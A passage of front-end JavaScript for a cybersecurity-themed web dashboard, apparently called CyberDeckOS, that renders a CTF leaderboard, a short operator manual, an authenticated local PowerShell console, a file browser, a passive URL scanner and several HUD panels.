            { key: 'gm', title: '🏆 TIER 1 // VERIFIED CISO GRANDMASTERS (150/150 • RANK 9)', sepCls: 'cmd-ctf-tier-sep cmd-ctf-tier-sep--gm' },
            { key: 'elite', title: '🔥 TIER 2 // ELITE & HARD SPECIALISTS (RANK 4–8)', sepCls: 'cmd-ctf-tier-sep cmd-ctf-tier-sep--elite' },
            { key: 'rising', title: '⚡ TIER 3 // RISING DEFENDERS & TRAINEES (RANK 0–3)', sepCls: 'cmd-ctf-tier-sep' }
          ];
          const dirTag = vWofSort === 'score-asc' ? 'LOW → HIGH SCORE' : 'HIGH → LOW SCORE';
          let rankIdx = 0;

          groups.forEach((grp) => {
            const bucket = list.filter((e) => getTierCat(e) === grp.key);
            if (!bucket.length) return;
            listMount.appendChild(SEC.el('div', { className: grp.sepCls }, [
              SEC.el('span', { text: grp.title }),
              SEC.el('span', { text: `${bucket.length} PROFILE(S) • ${dirTag}` })
            ]));
            bucket.forEach((e) => {
              rankIdx += 1;
              const isGm = grp.key === 'gm';
              const solvedArr = Array.isArray(e.solvedQuests) ? e.solvedQuests : [];
              const skillsArr = Array.isArray(e.skills) ? e.skills : [];
              const topIds = solvedArr.slice(0, 6).map((s) => s.id).join(', ');
              const regionLabel = e.location && !/^\d+\.\d+/.test(e.location) ? e.location : 'Global Defender Node';
              const bioSummary = solvedArr.length
                ? `Verified Defender Record: ${Number(e.xp || 0).toLocaleString()} XP earned • ${e.solvedCount}/${CTF_QUEST_CHAIN.length} missions completed (${topIds}${solvedArr.length > 6 ? ` +${solvedArr.length - 6} more` : ''}).`
                : `Entered the 150-Quest Big Arena at ${e.rankTitle} and actively building defensive cybersecurity skills.`;

              const missionsDrawer = SEC.el('div', { className: 'cmd-vwof-bio-missions is-hidden' });
              if (solvedArr.length) {
                solvedArr.slice(0, 30).forEach((sq) => {
                  missionsDrawer.appendChild(SEC.el('div', {}, [
                    SEC.el('strong', { text: `✓ ${sq.id} [${String(sq.tier || 'easy').toUpperCase()}] — ${sq.title || sq.id} (+${sq.xp || 100} XP)` }),
                    SEC.el('div', { text: `🎓 Skill: ${sq.domain || 'Cyber Defense'}${sq.lesson ? ` • ${sq.lesson}` : ''}` })
                  ]));
                });
              } else {
                missionsDrawer.appendChild(SEC.el('div', { text: 'No finished missions recorded yet.' }));
              }

              const toggleBtn = SEC.el('button', {
                type: 'button',
                className: 'cmd-mini-btn',
                text: `📖 BIO & MISSIONS (${solvedArr.length}) ▾`,
                onClick: () => {
                  const hid = missionsDrawer.classList.toggle('is-hidden');
                  toggleBtn.textContent = hid ? `📖 BIO & MISSIONS (${solvedArr.length}) ▾` : 'HIDE MISSIONS ▴';
                }
              });

              listMount.appendChild(SEC.el('article', { className: `cmd-vwof-bio-card${isGm ? ' is-gm' : ''}` }, [
                SEC.el('div', { className: 'cmd-vwof-bio-head' }, [
                  SEC.el('div', {}, [
                    SEC.el('div', { className: 'cmd-vwof-bio-name', text: `${isGm ? '🏆 ' : ''}#${rankIdx} ${e.callsign}${e.featured ? ' ★' : ''}` }),
                    SEC.el('div', { className: 'cmd-vwof-bio-role', text: e.roleTitle || (isGm ? 'Verified CISO Grandmaster (150/150)' : e.rankTitle) }),
                    SEC.el('div', { className: 'cmd-vwof-bio-priv', text: `🔒 IP PRIVACY PROTECTED • ${regionLabel}` })
                  ]),
                  SEC.el('span', { className: 'cmd-ctf-skill-pill', text: `${Number(e.xp || 0).toLocaleString()} XP` })
                ]),
                ...(e.bio ? [SEC.el('div', { className: 'cmd-vwof-bio-quote', text: `"${e.bio}"` })] : []),
                SEC.el('div', { className: 'cmd-vwof-bio-summary', text: bioSummary }),
                ...(skillsArr.length
                  ? [SEC.el('div', { className: 'cmd-ctf-skill-row' }, skillsArr.slice(0, 6).map((sk) => SEC.el('span', { className: 'cmd-ctf-skill-pill', text: `✓ ${sk}` })))]
                  : []),
                SEC.el('div', { className: 'cmd-action-row' }, [
                  toggleBtn,
                  ...(e.socialUrl && /^https:\/\//i.test(e.socialUrl)
                    ? [SEC.el('a', { className: 'cmd-ctf-wof-link', href: e.socialUrl, target: '_blank', rel: 'noopener noreferrer', text: '↗ Verified Link' })]
                    : [])
                ]),
                missionsDrawer
              ]));
            });
          });
        };

        const loadLiveWall = async () => {
          statusBadge.textContent = 'Syncing live Wall of Fame biographies...';
          const apiBase = resolveCtfLeaderboardOrigin();
          let data = null;
          if (apiBase.ok) {
            data = await fetch(`${apiBase.base}/api/public/ctf-leaderboard`, { cache: 'no-store' })
              .then((r) => (r.ok ? r.json() : null))
              .catch(() => null);
          }
          if (!data || !data.ok) {
            data = await fetch('assets/data/wall-of-fame.json', { cache: 'no-store' })
              .then((r) => (r.ok ? r.json() : null))
              .catch(() => null);
          }
          const entries = Array.isArray(data && data.entries) ? data.entries : [];
          const wof = Array.isArray(data && data.wallOfFame) && data.wallOfFame.length
            ? data.wallOfFame
            : entries.filter((e) => e.wallOfFameSubmitted || Number(e.solvedCount || 0) >= CTF_QUEST_CHAIN.length || Number(e.rank || 0) >= 9);
          vWofData = { wallOfFame: wof, entries };
          statusBadge.textContent = `🏆 ${wof.length} Grandmasters • ${entries.length} Live Defenders • Sorted High → Low • 🔒 Zero Real IP Leak`;
          renderCards();
        };

        searchIn.addEventListener('input', () => { vWofQuery = searchIn.value; renderCards(); });

        const wrap = SEC.el('div', { className: 'cmd-vwof-wrap' }, [
          SEC.el('div', { className: 'cmd-deck-sec-lbl', text: '🏆 WALL OF FAME // CATEGORIZED HIGH → LOW RANKING & CHALLENGER BIOGRAPHIES' }),
          SEC.el('div', { className: 'cmd-vwof-bar' }, [
            SEC.el('div', { className: 'cmd-vwof-tabs' }, [
              ...tabBtns,
              sortSel,
              SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: '↻', title: 'Refresh Live Wall of Fame', onClick: () => loadLiveWall() }),
              SEC.el('button', {
                type: 'button',
                className: 'cmd-mini-btn cmd-mini-btn--amber',
                text: '👤 SUBMIT BIO',
                onClick: () => { toggleVirtualDisplay(false); openCtfProfileModal(); }
              })
            ]),
            searchIn
          ]),
          statusBadge,
          listMount
        ]);
        bodyEl.appendChild(wrap);
        loadLiveWall();
        return;
      }

      if (appId === 'vmanual') {
        const MANUAL_TOPICS = {
          overview: 'CYBERDECK OS PROFESSIONAL v3.1.0 NEON APEX CINEMA & V-DISPLAY v12.0.0\n------------------------------------------------------------------------\n• Built for White-Hat Defenders, Forensic Investigators & Citizens.\n• 32 Native CyberDeckOS Linux Apps + 21 Integrated Web V-DISPLAY Tools.\n• Zero-Click Boot Auto-Sync Daemon, Hollywood Multi-Terminal Plymouth + KDE Splash.\n• 21 Watermarked 4K Wallpapers + AndroidOS-Style Window Transitions.',
          anon: 'ANONYMITY, TOR, PROXYCHAINS & WIREGUARD BEST PRACTICES\n------------------------------------------------------------------------\n1. Never stack Tor (127.0.0.1:9050) on top of Tor inside Residential Relay.\n   CyberDeckOS v3.1 & CyberBrowser v3.1 automatically strip loopback self-loops!\n2. Use 13 Anonymous Mode for fail-closed Tor + IPv6 Drop + DNS Lock.\n3. Use 23 VPN Hub for WireGuard .conf imports (0750 /etc/wireguard) & CloudWARP.\n4. Use 28 ProxyChains-NG Studio for CLI multi-hop chaining (proxychains4 -q <cmd>).',
          audit: 'CYBERAUDIT STUDIO & CYBERSHIELD ANTI-DDOS (AUTHORIZED ONLY)\n------------------------------------------------------------------------\n• 32 CyberAudit Studio combines Passive Headers/TLS/DNS inspection with\n  Nmap, Nikto, WhatWeb, Gobuster, OWASP ZAP & Burp Suite for authorized assets.\n• 30 CyberShield Anti-DDoS provides 4 real defensive layers (zero botnets!):\n  Kernel SYN-Cookies + nftables Feodo Blocklist + L7 Scrubbing Proxy + Edge API.',
          trace: 'CYBERTRACE OSINT & CYBERUNMASK ATTRIBUTION\n------------------------------------------------------------------------\n• Query live GeoIP, ASN, ISP, Reverse PTR & Proxy/CDN heuristics.\n• "No Reverse PTR Record" means the IP owner published no rDNS hostname.\n• Click "OPEN IN WORLD 3D" to inspect targets inside GOD\'S EYE 3D Earth.'
        };
        const manPre = SEC.el('pre', { className: 'cmd-vapp-pre', text: MANUAL_TOPICS.overview });
        bodyEl.appendChild(SEC.el('div', { className: 'cmd-deck-sec-lbl', text: '31 OPERATOR FIELD MANUAL // CYBERDECK OS v3.1 & V-DISPLAY v12.0' }));
        bodyEl.appendChild(SEC.el('div', { className: 'cmd-vapp-tabs' }, [
          ['OVERVIEW', 'overview'],
          ['ANON & VPN', 'anon'],
          ['AUDIT & ANTI-DDOS', 'audit'],
          ['OSINT TRACE', 'trace']
        ].map(([lbl, key]) => SEC.el('button', {
          type: 'button',
          className: 'cmd-mini-btn',
          text: lbl,
          onClick: () => { manPre.textContent = MANUAL_TOPICS[key]; playDeckSfx('tty-key'); }
        }))));
        bodyEl.appendChild(manPre);
        bodyEl.appendChild(SEC.el('div', { className: 'cmd-action-row' }, [
          SEC.el('button', { type: 'button', className: 'cmd-mini-btn cmd-mini-btn--ok', text: '↗ OPEN FULL ONLINE OPERATOR GUIDE', onClick: () => global.open('cyberdeckos-guide.html', '_blank', 'noopener,noreferrer') })
        ]));
        return;
      }

      if (appId === 'vpwsh') {
        const V_WHD_PS = {
          hasCustomProfile: true,
          shellLabel: 'PowerShell 7.4 // CyberDeckOS',
          loadMs: 36,
          cwd: '~',
          customBannerRaw: [
            '██╗    ██╗██╗  ██╗██╗████████╗███████╗██╗  ██╗ █████╗ ████████╗██████╗ ███████╗██╗   ██╗',
            '██║    ██║██║  ██║██║╚══██╔══╝██╔════╝██║  ██║██╔══██╗╚══██╔══╝██╔══██╗██╔════╝██║   ██║',
            '██║ █╗ ██║███████║██║   ██║   █████╗  ███████║███████║   ██║   ██║  ██║█████╗  ██║   ██║',
            '██║███╗██║██╔══██║██║   ██║   ██╔══╝  ██╔══██║██╔══██║   ██║   ██║  ██║██╔══╝  ╚██╗ ██╔╝',
            '╚███╔███╔╝██║  ██║██║   ██║   ███████╗██║  ██║██║  ██║   ██║   ██████╔╝███████╗ ╚████╔╝ ',
            ' ╚══╝╚══╝ ╚═╝  ╚═╝╚═╝   ╚═╝   ╚══════╝╚═╝  ╚═╝╚═╝  ╚═╝   ╚═╝   ╚═════╝ ╚══════╝  ╚═══╝  ',
            'x.com/TeamWhiteHatDev',
            '[ USER   ] whitehat',
            '[ SYSTEM ] CYBERDECKOS',
            '[ SHELL  ] PowerShell 7.4 // CyberDeckOS',
            '[ STATUS ] Online'
          ].join('\n'),
          customPromptRaw: '┌──F*ckTh3Syst3m(whitehat@CYBERDECKOS)-[~]\n└─$'
        };
        const ps = (hostAuthState.pwshState && hostAuthState.pwshState.hasCustomProfile) ? hostAuthState.pwshState : V_WHD_PS;
        const hasCustom = true;
        const activeCwd = hostAuthState.cwd || ps.cwd || '~';
        const outPre = SEC.el('div', { className: 'cmd-pwsh-screen' });
        const renderLog = () => {
          const curPs = (hostAuthState.pwshState && hostAuthState.pwshState.hasCustomProfile) ? hostAuthState.pwshState : V_WHD_PS;
          const curCwd = hostAuthState.cwd || curPs.cwd || activeCwd;
          outPre.textContent = '';
          outPre.appendChild(renderSharedCustomBanner(curPs));
          shellExecLog.slice(-12).forEach((ent) => {
            const entCwd = ent.cwd || curCwd;
            const pr = formatSharedCustomPrompt(curPs, entCwd);
            pr.topLines.forEach((tl) => outPre.appendChild(renderSharedPromptTop(tl)));
            outPre.appendChild(SEC.el('div', { className: 'cmd-pwsh-cmdline' }, [
              ...renderSharedPromptPrefix(pr.inputPrefix),
              SEC.el('span', { text: ` ${ent.command}` })
            ]));
            if (ent.stdout) outPre.appendChild(SEC.el('pre', { className: 'cmd-pwsh-stdout', text: ent.stdout }));
            if (ent.stderr) outPre.appendChild(SEC.el('pre', { className: 'cmd-pwsh-stderr', text: ent.stderr }));
          });
          outPre.scrollTop = outPre.scrollHeight;
        };
        renderLog();
        const vIn = SEC.el('input', {
          type: 'text',
          className: 'cmd-pwsh-input',
          placeholder: 'Run PowerShell cmdlet inside Virtual Screen (e.g. Get-Date, Get-Help, ls, ipconfig)...',
          autocomplete: 'off'
        });
        vIn.addEventListener('focus', () => { lastFocusedInput = vIn; });
        const activePr = hasCustom ? formatSharedCustomPrompt(ps, activeCwd) : null;
        const formEl = SEC.el('form', {
          className: 'cmd-pwsh-inputwrap',
          onSubmit: async (e) => {
            e.preventDefault();
            const val = vIn.value.trim();
            if (!val) return;
            vIn.value = '';
            if (hostAuthState.authenticated) {
              await runHostShellCommand('powershell', val);
              renderLog();
            } else {
              shellExecLog.push({ ts: new Date().toISOString().slice(11, 19), shell: 'powershell', cwd: 'V-SCREEN', command: val, exitCode: 0, durationMs: 1, stdout: '[SANDBOX] Authenticate via AUTH HOST on localhost to execute real Windows PowerShell commands.', stderr: '' });
              renderLog();
            }
          }
        }, [
          ...(hasCustom && activePr ? activePr.topLines.map((tl) => renderSharedPromptTop(tl)) : []),
          SEC.el('div', { className: 'cmd-pwsh-inputbar' }, [
            SEC.el('span', { className: 'cmd-pwsh-prompt' }, hasCustom && activePr
              ? renderSharedPromptPrefix(activePr.inputPrefix)
              : [document.createTextNode(`PS ${activeCwd}>`)]
            ),
            vIn,
            SEC.el('button', { type: 'submit', className: 'cmd-mini-btn cmd-mini-btn--ok', text: 'RUN ↵' })
          ])
        ]);
        bodyEl.appendChild(SEC.el('div', { className: `cmd-pwsh-console${hasCustom ? ' is-custom-profile' : ' is-stock-pwsh'}` }, [
          SEC.el('div', { className: 'cmd-pwsh-titlebar' }, [
            SEC.el('span', { text: `${ps?.shellLabel || 'PowerShell'} // DEV CLI (PYTHON • PIP • NPM • GIT)` }),
            SEC.el('div', { className: 'cmd-action-row' }, [
              SEC.el('button', { type: 'button', className: 'cmd-mini-btn cmd-mini-btn--ok', text: '↻ UPDATE GIT/NPM', onClick: async () => { await runDeckRepoUpdate('all', 'all'); renderLog(); } }),
              SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: 'PYTHON', onClick: async () => { await runHostShellCommand('powershell', 'python --version; pip --version'); renderLog(); } }),
              SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: 'NPM', onClick: async () => { await runHostShellCommand('powershell', 'node -v; npm -v'); renderLog(); } }),
              SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: 'GIT', onClick: async () => { await runHostShellCommand('powershell', 'git --version; git status -sb'); renderLog(); } }),
              SEC.el('button', {
                type: 'button',
                className: 'cmd-mini-btn',
                text: '↻ SYNC',
                onClick: async () => {
                  if (hostAuthState.authenticated) await fetchHostPwshState();
                  populateVirtualWindowBody('vpwsh', bodyEl, winObjRef);
                }
              })
            ])
          ]),
          outPre,
          formEl
        ]));
        if (hostAuthState.authenticated && (!ps || !ps.customPromptRaw)) {
          fetchHostPwshState().then(() => {
            if (bodyEl.isConnected) populateVirtualWindowBody('vpwsh', bodyEl, winObjRef);
          });
        }
        return;
      }

      if (appId === 'vfiles') {
        const fsInfo = hostAuthState.fsData;
        bodyEl.appendChild(
          SEC.el('div', { className: 'cmd-action-row' }, [
            ...(fsInfo && fsInfo.parent ? [SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: '⬆ UP', onClick: async () => { await fetchHostDirectory(fsInfo.parent); populateVirtualWindowBody('vfiles', bodyEl); } })] : []),
            SEC.el('button', {
              type: 'button',
              className: 'cmd-mini-btn',
              text: '↻ REFRESH',
              onClick: async () => {
                if (hostAuthState.authenticated) await fetchHostDirectory(hostAuthState.cwd || '');
                populateVirtualWindowBody('vfiles', bodyEl);
              }
            }),
            SEC.el('span', { className: 'cmd-deck-sec-lbl', text: fsInfo ? fsInfo.dir : '/virtual/fs-os' })
          ])
        );
        const listEl = SEC.el('div', { className: 'cmd-fs-list' });
        if (fsInfo && Array.isArray(fsInfo.entries)) {
          fsInfo.entries.slice(0, 60).forEach((ent) => {
            listEl.appendChild(
              SEC.el('button', {
                type: 'button',
                className: `cmd-fs-row${ent.isDir ? ' is-dir' : ''}`,
                onClick: async () => {
                  if (ent.isDir) {
                    await fetchHostDirectory(ent.fullPath);
                    populateVirtualWindowBody('vfiles', bodyEl);
                  } else {
                    launchVirtualApp('vpwsh');
                    runHostShellCommand('powershell', `Get-Item -LiteralPath "${ent.fullPath.replace(/"/g, '')}" | Format-List`);
                  }
                }
              }, [
                SEC.el('span', { className: 'cmd-fs-name', text: `${ent.isDir ? '📁 ' : '📄 '}${ent.name}` }),
                SEC.el('span', { className: 'cmd-fs-meta', text: ent.isDir ? '<DIR>' : `${ent.size} B` })
              ])
            );
          });
        } else {
          Object.keys(VIRTUAL_FILES).forEach((fname) => {
            listEl.appendChild(
              SEC.el('button', {
                type: 'button',
                className: 'cmd-fs-row',
                onClick: () => {
                  const padWin = launchVirtualApp('vpad');
                  const ta = padWin?.el?.querySelector('textarea');
                  if (ta) ta.value = VIRTUAL_FILES[fname].join('\n');
                }
              }, [
                SEC.el('span', { className: 'cmd-fs-name', text: `📄 ${fname}` }),
                SEC.el('span', { className: 'cmd-fs-meta', text: 'VIRTUAL' })
              ])
            );
          });
        }
        bodyEl.appendChild(listEl);
        return;
      }

      if (appId === 'vapps') {
        const list = [
          ...(hostAuthState.programsData?.builtins || [
            { key: 'chrome', name: 'Google Chrome', category: 'Browsers' },
            { key: 'powershell', name: 'PowerShell 7', category: 'Terminals' },
            { key: 'cmd', name: 'Command Prompt', category: 'Terminals' },
            { key: 'explorer', name: 'File Explorer', category: 'System' },
            { key: 'code', name: 'VS Code', category: 'Dev' },
            { key: 'notepad', name: 'Notepad', category: 'Utilities' },
            { key: 'calc', name: 'Calculator', category: 'Utilities' },
            { key: 'taskmgr', name: 'Task Manager', category: 'System' }
          ]),
          ...(hostAuthState.programsData?.installed || []).slice(0, 32)
        ];
        const grid = SEC.el('div', { className: 'cmd-programs-grid' }, list.map((p) =>
          SEC.el('div', { className: 'cmd-prog-card' }, [
            SEC.el('span', { className: 'cmd-prog-card__cat', text: p.category }),
            SEC.el('span', { className: 'cmd-prog-card__name', text: p.name }),
            SEC.el('button', { type: 'button', className: 'cmd-mini-btn cmd-mini-btn--ok', text: '▶ RUN', onClick: () => launchHostApp(p.key) })
          ])
        ));
        bodyEl.appendChild(grid);
        return;
      }

      if (appId === 'vweb') {
        const urlIn = SEC.el('input', {
          type: 'text',
          className: 'cmd-search-input',
          placeholder: 'Enter domain or URL to inspect (e.g. github.com)...',
          value: lastScanResult?.targetUrl || lastScanResult?.hostname || 'https://futuristicsoftwares.github.io'
        });
        const resBox = SEC.el('div', { className: 'cmd-deck-card' });
        const renderScanOut = (d) => {
          resBox.textContent = '';
          if (!d) {
            resBox.appendChild(SEC.el('div', { className: 'cmd-deck-empty', text: 'Enter any URL and click SCAN to run real passive DNS/TLS/Header intelligence inside the Virtual Display.' }));
            return;
          }
          if (d.loading) {
            resBox.appendChild(SEC.el('div', { className: 'cmd-deck-empty', text: `Scanning ${d.target}...` }));
            return;
          }
          if (d.error) {
            resBox.appendChild(SEC.el('div', { className: 'cmd-deck-empty', text: d.error }));
            return;
          }
          const sHost = d.hostname || d.host || d.targetUrl || 'Unknown';
          const sIp = d.network?.primaryIp || d.ip || 'Unresolved';
          const sStatus = d.httpStatus ?? d.statusCode ?? 'N/A';
          const sSrv = d.headers?.server || d.fingerprint?.webServer || d.server || 'Undisclosed';
          const sIsp = d.network?.isp || d.isp || 'Unknown ISP';
          const sGeo = d.network?.realLocationLabel || [d.network?.city, d.network?.country].filter(Boolean).join(', ') || d.location || 'Unknown';
          resBox.appendChild(kv('HOST / IP', `${sHost} (${sIp})`));
          resBox.appendChild(kv('GRADE / SCORE', `${d.grade || 'N/A'} (${d.score ?? 'N/A'}/100 • ${d.latencyMs ? `${d.latencyMs}ms` : 'LIVE'})`));
          resBox.appendChild(kv('SERVER / HTTP', `HTTP ${sStatus} • ${sSrv}`));
          resBox.appendChild(kv('ISP / GEO', `${sIsp} • ${sGeo}`));
          resBox.appendChild(kv('TLS ISSUER', d.tls?.issuerOrg || d.tls?.subjectCN || 'N/A'));
          if (Array.isArray(d.weaknesses) && d.weaknesses.length) {
            resBox.appendChild(kv('FINDINGS', `${d.weaknesses.length} Security Recommendations Detected`));
          }
        };
        renderScanOut(lastScanResult);
        const doScan = async () => {
          const target = urlIn.value.trim();
          if (!target) return;
          renderScanOut({ loading: true, target });
          try {
            const r = await fetch('/api/public/osint-scan', {
              method: 'POST',
              headers: { 'Content-Type': 'application/json' },
              body: JSON.stringify({ url: target })
            });
            const data = await r.json();
            lastScanResult = r.ok ? data : { error: data.error || `HTTP ${r.status}`, target };
            renderScanOut(lastScanResult);
          } catch (_e) {
            renderScanOut({ error: 'Local server required for passive URL scan.', target });
          }
        };
        bodyEl.appendChild(
          SEC.el('div', { className: 'cmd-action-row' }, [
            urlIn,
            SEC.el('button', { type: 'button', className: 'cmd-mini-btn cmd-mini-btn--ok', text: '🔍 SCAN', onClick: doScan }),
            SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: '🌐 OPEN TAB', onClick: () => { const u = urlIn.value.trim(); if (/^https?:\/\//i.test(u)) global.open(u, '_blank', 'noopener,noreferrer'); } })
          ])
        );
        bodyEl.appendChild(
          SEC.el('div', { className: 'cmd-action-row' }, [
            ['01 Home', 'index.html'], ['02 Gallery', 'gallery.html'], ['03 Store', 'store.html'], ['04 Security', 'security.html'], ['05 About', 'about.html']
          ].map(([lbl, href]) => SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: lbl, onClick: () => { global.location.href = href; } })))
        );
        bodyEl.appendChild(resBox);
        return;
      }

      if (appId === 'vpad') {
        const PAD_KEY = 'fs_cyberpad_notes_v10';
        let savedText = '';
        try { savedText = (global.localStorage && global.localStorage.getItem(PAD_KEY)) || ''; } catch (_e) { /* ignore */ }
        const area = SEC.el('textarea', {
          className: 'cmd-vpad-area',
          placeholder: 'FS-OS CyberPad // Type scripts, incident notes, IOCs, or developer memos (auto-saved locally)...'
        });
        area.value = savedText || '// FS-OS CYBERPAD // VIRTUAL SCREEN SCRATCHPAD\n// Operator: Team White Hat\n';
        area.addEventListener('input', () => {
          try { if (global.localStorage) global.localStorage.setItem(PAD_KEY, area.value); } catch (_e) { /* ignore */ }
        });
        bodyEl.appendChild(
          SEC.el('div', { className: 'cmd-action-row' }, [
            SEC.el('button', { type: 'button', className: 'cmd-mini-btn cmd-mini-btn--ok', text: '📋 COPY', onClick: () => { if (navigator.clipboard) navigator.clipboard.writeText(area.value).catch(() => {}); showToast('CyberPad copied to clipboard'); } }),
            SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: '⬇ EXPORT .TXT', onClick: () => { const blob = new Blob([area.value], { type: 'text/plain;charset=utf-8' }); const a = document.createElement('a'); a.href = URL.createObjectURL(blob); a.download = 'fs-os-cyberpad.txt'; a.click(); setTimeout(() => URL.revokeObjectURL(a.href), 1500); } }),
            SEC.el('button', { type: 'button', className: 'cmd-mini-btn cmd-mini-btn--amber', text: 'CLEAR', onClick: () => { area.value = ''; try { global.localStorage.removeItem(PAD_KEY); } catch (_e) { /* ignore */ } } })
          ])
        );
        bodyEl.appendChild(area);
        return;
      }

      if (appId === 'vcalc') {
        let expr = '';
        const disp = SEC.el('div', { className: 'cmd-vcalc-disp', text: '0' });
        const hexLbl = SEC.el('span', { text: 'HEX: 0x0' });
        const binLbl = SEC.el('span', { text: 'BIN: 0b0' });
        const updateBases = (val) => {
          const intVal = Number.isFinite(val) ? Math.trunc(val) : 0;
          hexLbl.textContent = `HEX: 0x${(intVal >>> 0).toString(16).toUpperCase()}`;
          binLbl.textContent = `BIN: 0b${(intVal >>> 0).toString(2).slice(-16)}`;
        };
        const pressCalc = (k) => {
          playDeckSfx('tty-key');
          if (k === 'C') { expr = ''; disp.textContent = '0'; updateBases(0); return; }
          if (k === '⌫') { expr = expr.slice(0, -1); disp.textContent = expr || '0'; return; }
          if (k === '=') {
            const res = safeCalcEval(expr);
            if (Number.isFinite(res)) {
              const out = String(Math.round(res * 1e9) / 1e9);
              expr = out;
              disp.textContent = out;
              updateBases(res);
            } else {
              disp.textContent = 'ERR';
            }
            return;
          }
          expr += k;
          disp.textContent = expr;
        };
        const keys = ['C', '(', ')', '⌫', '7', '8', '9', '/', '4', '5', '6', '*', '1', '2', '3', '-', '0', '.', '%', '+', '='];
        bodyEl.appendChild(disp);
        bodyEl.appendChild(SEC.el('div', { className: 'cmd-vcalc-bases' }, [hexLbl, binLbl]));
        bodyEl.appendChild(
          SEC.el('div', { className: 'cmd-vcalc-grid' }, keys.map((k) =>
            SEC.el('button', {
              type: 'button',
              className: `cmd-vcalc-key${k === '=' ? ' cmd-vcalc-key--eq' : ''}`,
              text: k,
              onClick: () => pressCalc(k)
            })
          ))
        );
        return;
      }

      if (appId === 'vhud-sysmon') {
        const si = hostAuthState.sysinfo;
        const fps = global.FS_HOLO ? global.FS_HOLO.getFps() : 60;
        const net = global.FS_HOLO ? global.FS_HOLO.getNetworkState() : { viewerIp: '127.0.0.1', githubIp: '185.199.108.153' };
        bodyEl.appendChild(
          SEC.el('div', { className: 'cmd-action-row' }, [
            SEC.el('span', { className: 'cmd-deck-sec-lbl', text: 'LIVE HARDWARE & NETWORK HUD DRAWER' }),
            SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: '↻ REFRESH', onClick: async () => { if (hostAuthState.authenticated) await fetchHostSysinfo(false); populateVirtualWindowBody('vhud-sysmon', bodyEl); } })
          ])
        );
        bodyEl.appendChild(
          SEC.el('div', { className: 'cmd-deck-card' }, [
            kv('HOST / USER', si ? `${si.hostname} (${si.username})` : 'Browser Sandbox'),
            kv('CPU / CORES', si ? `${si.cpuLoadPct}% • ${si.cpuCores} Cores` : `HUD ${fps} FPS • ${navigator.hardwareConcurrency || 8}T`),
            kv('RAM USAGE', si ? `${si.memUsedGb} / ${si.memTotalGb} GB (${si.memUsedPct}%)` : 'Protected Sandbox'),
            kv('CLIENT IP', `${net.viewerIp} (${net.viewerDevice || 'WORKSTATION'})`),
            kv('UPSTREAM', `FuturisticSoftwares.github.io -> ${net.githubIp}`),
            kv('POWERSHELL', hostAuthState.pwshState ? `${hostAuthState.pwshState.shellLabel} (${hostAuthState.pwshState.hasCustomProfile ? 'Custom $PROFILE' : 'Stock'})` : 'Standby')
          ])
        );
        return;
      }

      if (appId === 'vhud-threats') {
        const atks = Array.isArray(cachedThreatFeed?.liveAttacks) ? cachedThreatFeed.liveAttacks : [];
        bodyEl.appendChild(
          SEC.el('div', { className: 'cmd-action-row' }, [
            SEC.el('span', { className: 'cmd-deck-sec-lbl', text: `LIVE CYBER THREATS HUD DRAWER (${atks.length} ACTIVE)` }),
            SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: '↻ SYNC', onClick: async () => { await fetchThreatsForDeck(); populateVirtualWindowBody('vhud-threats', bodyEl); } })
          ])
        );
        const list = SEC.el('div', { className: 'cmd-data-list' });
        if (atks.length) {
          atks.slice(0, 28).forEach((a) => {
            list.appendChild(SEC.el('div', { className: 'cmd-data-row cmd-data-row--danger' }, [
              SEC.el('strong', { text: `[${String(a.attackType || 'ATK').toUpperCase()}] ${a.srcIp} (${a.srcCountry}) -> ${a.dstName}` }),
              SEC.el('span', { text: `${a.srcIsp} • ${a.vector} [${a.mitreId || 'LIVE'}]` })
            ]));
          });
        } else {
          list.appendChild(SEC.el('div', { className: 'cmd-deck-empty', text: 'Click ↻ SYNC to pull live SANS / Feodo / PhishStats / Ransomware feeds.' }));
        }
        bodyEl.appendChild(list);
        return;
      }

      if (appId === 'vhud-sats') {
        const sats = Array.isArray(cachedSatFeed) ? cachedSatFeed : [];
        bodyEl.appendChild(
          SEC.el('div', { className: 'cmd-action-row' }, [
            SEC.el('span', { className: 'cmd-deck-sec-lbl', text: `3D ORBITAL SATELLITES HUD DRAWER (${sats.length} TRACKED)` }),
            SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: '↻ SYNC', onClick: async () => { await fetchSatellitesForDeck(); populateVirtualWindowBody('vhud-sats', bodyEl); } })
          ])
        );
        const list = SEC.el('div', { className: 'cmd-data-list' });
        if (sats.length) {
          sats.slice(0, 35).forEach((s) => {
            list.appendChild(SEC.el('div', { className: 'cmd-data-row' }, [
              SEC.el('strong', { text: `${s.name} [NORAD ${s.norad}]` }),
              SEC.el('span', { text: `${String(s.cat || 'ORB').toUpperCase()} • ${s.agency || 'Space'} • INC ${Number(s.inc || 0).toFixed(1)}°` })
            ]));
          });
        } else {
          list.appendChild(SEC.el('div', { className: 'cmd-deck-empty', text: 'Click ↻ SYNC to pull 322 live CelesTrak orbital craft.' }));
        }
        bodyEl.appendChild(list);
        return;
      }

      if (appId === 'vtaskmgr') {
        const si = hostAuthState.sysinfo;
        bodyEl.appendChild(
          SEC.el('div', { className: 'cmd-action-row' }, [
            SEC.el('span', { className: 'cmd-deck-sec-lbl', text: `FS-OS VIRTUAL PROCESS & TASK MANAGER (${vOpenWindows.size} ACTIVE)` }),
            SEC.el('button', { type: 'button', className: 'cmd-mini-btn', text: '↻ REFRESH', onClick: () => populateVirtualWindowBody('vtaskmgr', bodyEl, winObjRef) })
          ])
        );
        bodyEl.appendChild(
          SEC.el('div', { className: 'cmd-deck-card' }, [
            kv('KERNEL / DISPLAY', `FS-OS Virtual Screen v${deckManifest.version || '12.0.0'} NEON APEX (${vDisplayFull ? 'FULL MONITOR' : 'DOCKED'})`),
            kv('HOST CPU / RAM', si ? `CPU ${si.cpuLoadPct}% (${si.cpuCores}C) • RAM ${si.memUsedGb}/${si.memTotalGb} GB (${si.memUsedPct}%)` : `HUD ${global.FS_HOLO ? global.FS_HOLO.getFps() : 60} FPS • Protected Sandbox`)
          ])
        );
        const procList = SEC.el('div', { className: 'cmd-data-list' });
        let pIdx = 101;
